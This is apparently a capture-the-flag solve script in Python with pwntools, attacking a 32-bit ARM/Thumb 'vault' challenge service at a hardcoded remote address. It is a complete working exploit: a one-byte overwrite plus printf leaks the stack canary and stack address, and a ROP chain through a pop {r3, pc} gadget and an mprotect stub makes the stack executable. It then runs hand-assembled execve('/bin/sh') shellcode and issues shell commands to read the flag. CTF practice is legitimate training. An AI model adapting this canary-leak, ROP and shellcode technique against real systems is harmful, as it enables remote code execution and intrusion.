#!/usr/bin/env python3
"""
CNCC 2026 — PWN #Alpha — "vault" (32-bit little-endian ARM / Thumb, PIE, dynamic)
Remote: 169.58.126.107:5004

Overview
--------
`vuln()` allocates a 0x48-byte frame, sets r7 = sp, and:
    read(0, r7+4, 65)            # name   -> 65th byte overwrites canary[0] at r7+0x44
    printf("Hello, %s", r7+4)    # leaks canary[1:4] + saved r7
    read(0, r7+4, 150)           # message -> full control of canary / saved r7 / saved lr
    puts("Message received.")
    canary check ([r7+0x44])
    epilogue: adds r7,#0x48; mov sp,r7; pop {r7, pc}

The program is a fixed PIE under qemu-arm (base 0x40000000, leaked by the
"[debug] build id: 0x40000945" banner), so every code address is constant.

Rather than fight an unknown armhf libc, the exploit uses a gadget already in
the binary plus its own mprotect stub:

  pop {r3, pc}                 @ 0x676   (runtime 0x40000676)
  mprotect stub                @ 0x9c2   (runtime 0x400009c2):
        mov r0, r3
        movw r1, #0xf000 ; movt r1, #0xffff ; ands r0, r1   ; r0 = r3 & ~0xfff
        movs r1, #1 ; lsls r1, r1, #0xc                      ; r1 = 0x1000
        movs r2, #7                                           ; PROT_RWX
        movw r7, #0x7d                                        ; __NR_mprotect
        svc #0
        adds r3, r3, #1
        bx r3                                                 ; jump to r3 (Thumb)

Chain (message layout, buf = r7+4):
    msg[0:28]  Thumb execve("/bin/sh", argv, NULL) shellcode  (A = buf)
    msg[64:68] canary
    msg[68:72] saved r7 (junk)
    msg[72:76] 0x40000677  -> pop {r3, pc}
    msg[76:80] buf         -> r3 = shellcode address
    msg[80:84] 0x400009c3  -> mprotect stub (Thumb)
  After the stub mprotects the stack page RWX and `bx r3`, the shellcode runs
  and execve's /bin/sh, which is connected to the socket.

Shellcode (28 bytes, Thumb):
    adr r0, binsh      ; r0 = buf+12
    adr r1, argv       ; r1 = buf+20
    movs r2, #0
    movs r7, #11       ; __NR_execve
    svc #0
    nop
    binsh: "/bin/sh\0"
    argv:  {binsh, NULL}

Usage:
    python3 solve.py                 # default 169.58.126.107:5004
    python3 solve.py --host H --port P
"""
import argparse
import re
import socket
import struct
import sys
import time

from pwn import context, p32, remote, u32

context.log_level = "error"

PIE = 0x40000000
GADGET = PIE + 0x676 + 1  # pop {r3, pc}   (Thumb bit set)
STUB = PIE + 0x9C2 + 1    # mprotect(r3&~0xfff,0x1000,7); bx r3   (Thumb)

OFF_CANARY = 64
OFF_SAVED_R7 = 68
OFF_SAVED_LR = 72
OFF_R3 = 76
OFF_STUB = 80
BUF_FROM_SAVED_R7 = 0x4C  # buf = saved_r7 - 0x4C


def start(host, port):
    io = remote(host, port, timeout=10)
    try:
        io.sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    except Exception:
        pass
    return io


def leak(io):
    io.recvuntil(b"Enter your name: ", timeout=8)
    io.send(b"A" * 64 + b"\x41")  # 65 bytes: overwrite canary[0]
    data = io.recvuntil(b"Leave a message for the vault keeper: ", timeout=8)
    if b"Hello, " not in data:
        return None
    body = data.split(b"Hello, ", 1)[1].split(b"\n", 1)[0]
    if len(body) < 72:
        return None
    canary = b"\x00" + body[65:68]  # canary[0] is always 0x00
    saved_r7 = u32(body[68:72])
    buf = saved_r7 - BUF_FROM_SAVED_R7
    return canary, buf


def shellcode(buf):
    # Thumb execve("/bin/sh", {"/bin/sh", NULL}, NULL); A = buf (4-byte aligned)
    sc = bytearray(
        struct.pack("<HHHHHH", 0xA002, 0xA104, 0x2200, 0x270B, 0xDF00, 0xBF00)
    )
    sc += b"/bin/sh\x00"
    sc += struct.pack("<II", buf + 12, 0)
    return bytes(sc)


def build_payload(canary, buf):
    msg = bytearray(150)
    sc = shellcode(buf)
    msg[0 : len(sc)] = sc
    msg[OFF_CANARY : OFF_CANARY + 4] = canary
    msg[OFF_SAVED_R7 : OFF_SAVED_R7 + 4] = p32(0)  # junk r7
    msg[OFF_SAVED_LR : OFF_SAVED_LR + 4] = p32(GADGET)  # pop {r3, pc}
    msg[OFF_R3 : OFF_R3 + 4] = p32(buf)  # r3 = shellcode
    msg[OFF_STUB : OFF_STUB + 4] = p32(STUB)  # mprotect + bx r3
    return bytes(msg)


def exploit(host, port, command=b"cat /flag/flag.txt; echo __END__\n", timeout=3.0):
    io = start(host, port)
    try:
        r = leak(io)
        if r is None:
            return None, b""
        canary, buf = r
        io.send(build_payload(canary, buf))
        time.sleep(0.6)
        try:
            io.recvrepeat(0.6)  # drain "Message received."
        except Exception:
            pass
        io.send(command)
        time.sleep(0.6)
        try:
            out = io.recvrepeat(timeout)
        except Exception:
            out = b""
        return buf, out
    finally:
        try:
            io.close()
        except Exception:
            pass


def main():
    ap = argparse.ArgumentParser(description="PWN#Alpha vault exploit (ARM/Thumb)")
    ap.add_argument("--host", default="169.58.126.107")
    ap.add_argument("--port", type=int, default=5004)
    ap.add_argument("--cmd", default=None, help="command to run in the shell")
    ap.add_argument("--tries", type=int, default=6)
    args = ap.parse_args()

    cmd = (
        args.cmd.encode() + b"\n"
        if args.cmd
        else b"cat /flag/flag.txt; cat /flag.txt; echo __END__\n"
    )

    for i in range(args.tries):
        buf, out = exploit(args.host, args.port, cmd)
        if buf is None:
            continue
        m = re.search(rb"CTF\{[^}]*\}", out)
        if m:
            print("[+] FLAG: %s" % m.group(0).decode())
            return
        # keep last output for diagnostics
        last = out
    print("[-] no CTF{...} found")
    try:
        print(last.decode("latin1", "replace"))
    except Exception:
        pass
    sys.exit(1)


if __name__ == "__main__":
    main()
